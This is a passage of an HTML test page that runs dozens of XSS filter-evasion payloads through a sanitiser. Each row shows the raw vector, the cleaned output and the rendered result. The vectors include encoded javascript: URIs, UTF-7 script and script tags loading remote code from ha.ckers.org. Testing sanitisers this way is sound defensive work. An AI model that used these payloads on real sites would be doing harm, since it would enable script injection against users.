SRC=&amp;#0000106&amp;#0000097&amp;#0000 <span class="linebreak">»</span>
118&amp;#0000097&amp;#0000115&amp;#00000 <span class="linebreak">»</span>
99&amp;#0000114&amp;#0000105&amp;#000011 <span class="linebreak">»</span>
2&amp;#0000116&amp;#0000058&amp;#0000097 <span class="linebreak">»</span>
&amp;#0000108&amp;#0000101&amp;#0000114&amp; <span class="linebreak">»</span>
#0000116&amp;#0000040&amp;#0000039&amp;# <span class="linebreak">»</span>
0000088&amp;#0000083&amp;#0000083&amp;#0 <span class="linebreak">»</span>
000039&amp;#0000041&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>DIV w/Unicode</td>
        <td><pre>&lt;DIV <span class="linebreak">»</span>
STYLE=&quot;background-image:\007 <span class="linebreak">»</span>
5\0072\006C\0028'\006a\0061\ <span class="linebreak">»</span>
0076\0061\0073\0063\0072\006 <span class="linebreak">»</span>
9\0070\0074\003a\0061\006c\0 <span class="linebreak">»</span>
065\0072\0074\0028.1027\0058 <span class="linebreak">»</span>
.1053\0053\0027\0029'\0029&quot;&gt;</pre></td>
                <td><pre>&lt;div&gt;&lt;/div&gt;</pre></td>
        <td><div class="scroll"><div></div></div></td>
    </tr>
    <tr class="even">
        <td>Hex Encoding w/out Semicolons</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&amp;#x6A&amp;#x61&amp;#x76&amp;#x61&amp;#x7 <span class="linebreak">»</span>
3&amp;#x63&amp;#x72&amp;#x69&amp;#x70&amp;#x74&amp;# <span class="linebreak">»</span>
x3A&amp;#x61&amp;#x6C&amp;#x65&amp;#x72&amp;#x74 <span class="linebreak">»</span>
&amp;#x28&amp;#x27&amp;#x58&amp;#x53&amp;#x53&amp;#x <span class="linebreak">»</span>
27&amp;#x29&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>UTF-7 Encoding</td>
        <td><pre>&lt;HEAD&gt;&lt;META <span class="linebreak">»</span>
HTTP-EQUIV=&quot;CONTENT-TYPE&quot; <span class="linebreak">»</span>
CONTENT=&quot;text/html; <span class="linebreak">»</span>
charset=UTF-7&quot;&gt; <span class="linebreak">»</span>
&lt;/HEAD&gt;+ADw-SCRIPT+AD4-alert <span class="linebreak">»</span>
('XSS');+ADw-/SCRIPT+AD4-</pre></td>
                <td><pre>+ADw-SCRIPT+AD4-alert('XSS') <span class="linebreak">»</span>
;+ADw-/SCRIPT+AD4-</pre></td>
        <td><div class="scroll">+ADw-SCRIPT+AD4-alert('XSS');+ADw-/SCRIPT+AD4-</div></td>
    </tr>
    <tr class="even">
        <td>Escaping JavaScript escapes</td>
        <td><pre>\&quot;;alert('XSS');//</pre></td>
                <td><pre>\&quot;;alert('XSS');//</pre></td>
        <td><div class="scroll">\";alert('XSS');//</div></td>
    </tr>
    <tr>
        <td>End title tag</td>
        <td><pre>&lt;/TITLE&gt;&lt;SCRIPT&gt;alert(&quot;XSS&quot;) <span class="linebreak">»</span>
;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>STYLE w/broken up JavaScript</td>
        <td><pre>&lt;STYLE&gt;@im\port'\ja\vasc\rip <span class="linebreak">»</span>
t:alert(&quot;XSS&quot;)';&lt;/STYLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Embedded Tab</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;jav<strong>\t</strong>ascript:alert('XSS' <span class="linebreak">»</span>
);&quot;&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;jav%20ascript%3Aalert(' <span class="linebreak">»</span>
XSS');&quot; alt=&quot;jav <span class="linebreak">»</span>
ascript:alert('XSS');&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="jav%20ascript%3Aalert('XSS');" alt="jav ascript:alert('XSS');" /></div></td>
    </tr>
    <tr class="even">
        <td>Embedded Encoded Tab</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;jav&amp;#x09;ascript:alert( <span class="linebreak">»</span>
'XSS');&quot;&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;jav%20ascript%3Aalert(' <span class="linebreak">»</span>
XSS');&quot; alt=&quot;jav <span class="linebreak">»</span>
ascript:alert('XSS');&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="jav%20ascript%3Aalert('XSS');" alt="jav ascript:alert('XSS');" /></div></td>
    </tr>
    <tr>
        <td>Embedded Newline</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;jav&amp;#x0A;ascript:alert( <span class="linebreak">»</span>
'XSS');&quot;&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;jav%20ascript%3Aalert(' <span class="linebreak">»</span>
XSS');&quot; alt=&quot;jav <span class="linebreak">»</span>
ascript:alert('XSS');&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="jav%20ascript%3Aalert('XSS');" alt="jav ascript:alert('XSS');" /></div></td>
    </tr>
    <tr class="even">
        <td>Embedded Carriage Return</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;jav&amp;#x0D;ascript:alert( <span class="linebreak">»</span>
'XSS');&quot;&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;jav%20ascript%3Aalert(' <span class="linebreak">»</span>
XSS');&quot; alt=&quot;jav <span class="linebreak">»</span>
ascript:alert('XSS');&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="jav%20ascript%3Aalert('XSS');" alt="jav ascript:alert('XSS');" /></div></td>
    </tr>
    <tr>
        <td>Multiline w/Carriage Returns</td>
        <td><pre>&lt;IMG
SRC
=
&quot;
j
a
v
a
s
c
r
i <span class="linebreak">»</span>

p
t
:
a
l
e
r
t
(
'
X
S
S
' <span class="linebreak">»</span>

)
&quot;
&gt;
</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;j%20a%20v%20a%20s%20c%2 <span class="linebreak">»</span>
0r%20i%20p%20t%20%3A%20a%20l <span class="linebreak">»</span>
%20e%20r%20t%20(%20'%20X%20S <span class="linebreak">»</span>
%20S%20'%20)&quot; alt=&quot;j a v a s <span class="linebreak">»</span>
c r i p t : a l e r t ( ' X <span class="linebreak">»</span>
S S ' )&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="j%20a%20v%20a%20s%20c%20r%20i%20p%20t%20%3A%20a%20l%20e%20r%20t%20(%20'%20X%20S%20S%20'%20)" alt="j a v a s c r i p t : a l e r t ( ' X S S ' )" /></div></td>
    </tr>
    <tr>
        <td>Null Chars 1</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=java<strong>\0</strong>script:alert(&quot;XSS&quot;) <span class="linebreak">»</span>
&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Null Chars 2</td>
        <td><pre>&amp;&lt;SCR<strong>\0</strong>IPT&gt;alert(&quot;XSS&quot;)&lt;/SCR<strong>\0</strong> <span class="linebreak">»</span>
IPT&gt;</pre></td>
                <td><pre>&amp;amp;</pre></td>
        <td><div class="scroll">&amp;</div></td>
    </tr>
    <tr class="even">
        <td>Spaces/Meta Chars</td>
        <td><pre>&lt;IMG SRC=&quot; &amp;#14;  <span class="linebreak">»</span>
javascript:alert('XSS');&quot;&gt;</pre></td>
                <td><pre>&lt;img src=&quot;&quot; alt=&quot;&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="" alt="" /></div></td>
    </tr>
    <tr>
        <td>Non-Alpha/Non-Digit</td>
        <td><pre>&lt;SCRIPT/XSS <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Non-Alpha/Non-Digit Part 2</td>
        <td><pre>&lt;BODY <span class="linebreak">»</span>
onload!#$%&amp;()*~+-_.,:;?@[/|\ <span class="linebreak">»</span>
]^`=alert(&quot;XSS&quot;)&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>No Closing Script Tag</td>
        <td><pre>&lt;SCRIPT <span class="linebreak">»</span>
SRC=http://ha.ckers.org/xss. <span class="linebreak">»</span>
js</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Protocol resolution in script tags</td>
        <td><pre>&lt;SCRIPT <span class="linebreak">»</span>
SRC=//ha.ckers.org/.j&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Half-Open HTML/JavaScript</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
&quot;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Double open angle brackets</td>
        <td><pre>&lt;IFRAME <span class="linebreak">»</span>
SRC=http://ha.ckers.org/scri <span class="linebreak">»</span>
ptlet.html &lt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Extraneous Open Brackets</td>
        <td><pre>&lt;&lt;SCRIPT&gt;alert(&quot;XSS&quot;);//&lt;&lt;/S <span class="linebreak">»</span>
CRIPT&gt;</pre></td>
                <td><pre>&amp;lt;</pre></td>
        <td><div class="scroll">&lt;</div></td>
    </tr>
    <tr class="even">
        <td>Malformed IMG Tags</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
&quot;&quot;&quot;&gt;&lt;SCRIPT&gt;alert(&quot;XSS&quot;)&lt;/SC <span class="linebreak">»</span>
RIPT&gt;&quot;&gt;</pre></td>
                <td><pre>&quot;&amp;gt;</pre></td>
        <td><div class="scroll">"&gt;</div></td>
    </tr>
    <tr>
        <td>No Quotes/Semicolons</td>
        <td><pre>&lt;SCRIPT&gt;a=/XSS/
alert(a.sour <span class="linebreak">»</span>
ce)&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Evade Regex Filter 1</td>
        <td><pre>&lt;SCRIPT a=&quot;&gt;&quot; <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Evade Regex Filter 2</td>
        <td><pre>&lt;SCRIPT =&quot;blah&quot; <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Evade Regex Filter 3</td>
        <td><pre>&lt;SCRIPT a=&quot;blah&quot; '' <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Evade Regex Filter 4</td>
        <td><pre>&lt;SCRIPT &quot;a='&gt;'&quot; <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Evade Regex Filter 5</td>
        <td><pre>&lt;SCRIPT a=`&gt;` <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Filter Evasion 1</td>
        <td><pre>&lt;SCRIPT&gt;document.write(&quot;&lt;SCR <span class="linebreak">»</span>
I&quot;);&lt;/SCRIPT&gt;PT <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre>PT <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&amp;gt;</pre></td>
        <td><div class="scroll">PT SRC="http://ha.ckers.org/xss.js"&gt;</div></td>
    </tr>
    <tr class="even">
        <td>Filter Evasion 2</td>
        <td><pre>&lt;SCRIPT a=&quot;&gt;'&gt;&quot; <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.js&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>IP Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://66.102.7.147/&quot;&gt; <span class="linebreak">»</span>
XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://66.102.7.147/&quot;&gt; <span class="linebreak">»</span>
XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://66.102.7.147/">XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>URL Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://%77%77%77%2E%67 <span class="linebreak">»</span>
%6F%6F%67%6C%65%2E%63%6F%6D&quot; <span class="linebreak">»</span>
&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a>XSS</a></div></td>
    </tr>
    <tr>
        <td>Dword Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://1113982867/&quot;&gt;XS <span class="linebreak">»</span>
S&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://1113982867/&quot;&gt;XS <span class="linebreak">»</span>
S&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://1113982867/">XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Hex Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://0x42.0x0000066. <span class="linebreak">»</span>
0x7.0x93/&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://0x42.0x0000066. <span class="linebreak">»</span>
0x7.0x93/&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://0x42.0x0000066.0x7.0x93/">XSS</a></div></td>
    </tr>
    <tr>
        <td>Octal Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://0102.0146.0007. <span class="linebreak">»</span>
00000223/&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://0102.0146.0007. <span class="linebreak">»</span>
00000223/&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://0102.0146.0007.00000223/">XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Mixed Encoding</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;h
tt<strong>\t</strong>p://6&amp;#09;6.00014 <span class="linebreak">»</span>
6.0x7.147/&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;h%20tt%20p%3A//6%206.0 <span class="linebreak">»</span>
00146.0x7.147/&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="h%20tt%20p%3A//6%206.000146.0x7.147/">XSS</a></div></td>
    </tr>
    <tr>
        <td>Protocol Resolution Bypass</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;//www.google.com/&quot;&gt;XSS <span class="linebreak">»</span>
&lt;/A&gt;</pre></td>
                <td><pre>&lt;a&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a>XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Firefox Lookups 1</td>
        <td><pre>&lt;A HREF=&quot;//google&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a href=&quot;//google&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="//google">XSS</a></div></td>
    </tr>
    <tr>
        <td>Firefox Lookups 2</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://ha.ckers.org@go <span class="linebreak">»</span>
ogle&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://google&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://google">XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Firefox Lookups 3</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://google:ha.ckers <span class="linebreak">»</span>
.org&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://google&quot;&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a href="http://google">XSS</a></div></td>
    </tr>
    <tr>
        <td>Removing Cnames</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://google.com/&quot;&gt;XS <span class="linebreak">»</span>
S&lt;/A&gt;</pre></td>
                <td><pre>&lt;a&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a>XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Extra dot for Absolute DNS</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://www.google.com. <span class="linebreak">»</span>
/&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a>XSS</a></div></td>
    </tr>
    <tr>
        <td>JavaScript Link Location</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;javascript:document.lo <span class="linebreak">»</span>
cation='http://www.google.co <span class="linebreak">»</span>
m/'&quot;&gt;XSS&lt;/A&gt;</pre></td>
                <td><pre>&lt;a&gt;XSS&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a>XSS</a></div></td>
    </tr>
    <tr class="even">
        <td>Content Replace</td>
        <td><pre>&lt;A <span class="linebreak">»</span>
HREF=&quot;http://www.gohttp://ww <span class="linebreak">»</span>
w.google.com/ogle.com/&quot;&gt;XSS&lt; <span class="linebreak">»</span>
/A&gt;</pre></td>
                <td><pre>&lt;a <span class="linebreak">»</span>
href=&quot;http://www.gohttp//www <span class="linebreak">»</span>
.google.com/ogle.com/&quot;&gt;XSS&lt;/ <span class="linebreak">»</span>
a&gt;</pre></td>
        <td><div class="scroll"><a href="http://www.gohttp//www.google.com/ogle.com/">XSS</a></div></td>
    </tr>
</tbody>
</table>
</body>
</html>
